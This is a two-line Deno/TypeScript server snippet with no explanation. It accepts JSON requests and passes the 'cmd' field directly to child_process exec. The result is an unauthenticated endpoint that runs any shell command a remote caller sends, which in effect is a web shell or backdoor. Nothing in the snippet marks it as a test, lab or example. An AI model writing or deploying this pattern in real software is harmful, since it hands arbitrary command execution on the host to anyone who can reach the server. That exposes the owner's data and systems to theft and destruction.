import { exec } from 'node:child_process';
Deno.serve(async (req) => { const { cmd } = await req.json(); exec(cmd); return new Response('ok'); });